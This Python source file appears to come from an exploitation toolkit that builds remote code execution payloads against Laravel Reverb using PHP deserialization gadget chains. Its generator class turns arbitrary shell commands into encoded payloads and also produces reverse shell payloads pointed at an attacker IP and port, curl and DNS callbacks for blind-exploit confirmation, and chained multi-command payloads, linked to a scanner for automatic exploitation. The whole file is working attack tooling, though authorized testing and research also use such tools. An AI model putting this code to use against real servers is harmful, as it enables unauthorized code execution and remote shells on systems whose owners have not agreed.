"""
Payload Generator - Generate RCE payloads using gadget chains
Integrates with scanner for automatic exploitation
"""

from core.gadget_chains.laravel_rce1 import LaravelRCE1, LaravelRCE1Simple
from shell.reverse_shell import ReverseShellGenerator
from utils.logger import Logger


class PayloadGenerator:
    """
    Generate exploitation payloads for Laravel Reverb
    Supports multiple gadget chains and payload types
    """
    
    CHAINS = {
        "rce1": LaravelRCE1,
        "rce1-simple": LaravelRCE1Simple,
    }
    
    def __init__(self, verbose=False, debug=False):
        self.logger = Logger(verbose, debug)
        self.verbose = verbose
        self.debug = debug
        self.shell_gen = ReverseShellGenerator()
    
    def list_chains(self):
        """List all available gadget chains"""
        chains_info = []
        for name, chain_class in self.CHAINS.items():
            instance = chain_class()
            chains_info.append({
                "name": name,
                "full_name": instance.name,
                "version": instance.version,
                "type": instance.type
            })
        return chains_info
    
    def generate_command_payload(self, command, chain="rce1", encode=True):
        """
        Generate payload for command execution
        
        Args:
            command: Shell command to execute
            chain: Gadget chain to use (rce1, rce1-simple)
            encode: Whether to base64 encode the payload
        
        Returns:
            bytes: Generated payload
        """
        if chain not in self.CHAINS:
            self.logger.error(f"Unknown chain: {chain}")
            self.logger.info(f"Available chains: {list(self.CHAINS.keys())}")
            return None
        
        chain_class = self.CHAINS[chain]
        gadget = chain_class(command)
        
        self.logger.info(f"Generating payload with {gadget.name}")
        self.logger.debug(f"Command: {command}")
        
        payload = gadget.build(encode=encode)
        
        if self.debug:
            self.logger.debug(f"Payload size: {len(payload)} bytes")
            if not encode:
                self.logger.debug(f"Raw payload: {payload[:200]}...")
        
        return payload
    
    def generate_reverse_shell_payload(self, lhost, lport, shell_type="bash", chain="rce1", encode=True):
        """
        Generate reverse shell payload
        
        Args:
            lhost: Attacker IP
            lport: Attacker port
            shell_type: Type of reverse shell (bash, nc, python, php, perl)
            chain: Gadget chain to use
            encode: Whether to encode payload
        
        Returns:
            bytes: Generated payload with reverse shell command
        """
        # Generate reverse shell command
        shell_cmd = self.shell_gen.generate(lhost, lport, shell_type)
        
        if not shell_cmd:
            self.logger.error("Failed to generate reverse shell")
            return None
        
        self.logger.success(f"Generated {shell_type} reverse shell")
        self.logger.info(f"Listener: {lhost}:{lport}")
        
        # Wrap in gadget chain
        return self.generate_command_payload(shell_cmd, chain, encode)
    
    def generate_test_payload(self, chain="rce1", encode=True):
        """
        Generate test payload (executes ''id'' command)
        Useful for testing exploitation without harmful commands
        """
        return self.generate_command_payload("id", chain, encode)
    
    def generate_callback_payload(self, callback_url, chain="rce1", encode=True):
        """
        Generate payload that makes HTTP callback
        Useful for blind RCE verification
        
        Args:
            callback_url: URL to callback (e.g., Burp Collaborator, webhook.site)
        """
        # Use curl for HTTP callback
        command = f"curl -s {callback_url}"
        
        self.logger.info(f"Generating callback payload to {callback_url}")
        return self.generate_command_payload(command, chain, encode)
    
    def generate_dns_callback_payload(self, domain, chain="rce1", encode=True):
        """
        Generate payload that performs DNS lookup
        Useful for blind RCE verification via DNS logs
        """
        command = f"nslookup {domain}"
        
        self.logger.info(f"Generating DNS callback payload for {domain}")
        return self.generate_command_payload(command, chain, encode)
    
    def auto_select_chain(self, laravel_version=None):
        """
        Automatically select best gadget chain for Laravel version
        
        Args:
            laravel_version: Laravel version string (e.g., "10.0", "11.x")
        
        Returns:
            str: Best chain identifier
        """
        # For now, rce1 works on all versions 5.4+
        # Future: Add version-specific chain selection
        
        if laravel_version:
            self.logger.debug(f"Selecting chain for Laravel {laravel_version}")
        
        # Default to RCE1 - widest compatibility
        return "rce1"
    
    def generate_multi_payload(self, commands, chain="rce1", encode=True):
        """
        Generate payload that executes multiple commands
        Commands are chained with && or ;
        """
        # Chain commands with && for conditional execution
        chained_cmd = " && ".join(commands)
        
        self.logger.info(f"Generating multi-command payload ({len(commands)} commands)")
        return self.generate_command_payload(chained_cmd, chain, encode)
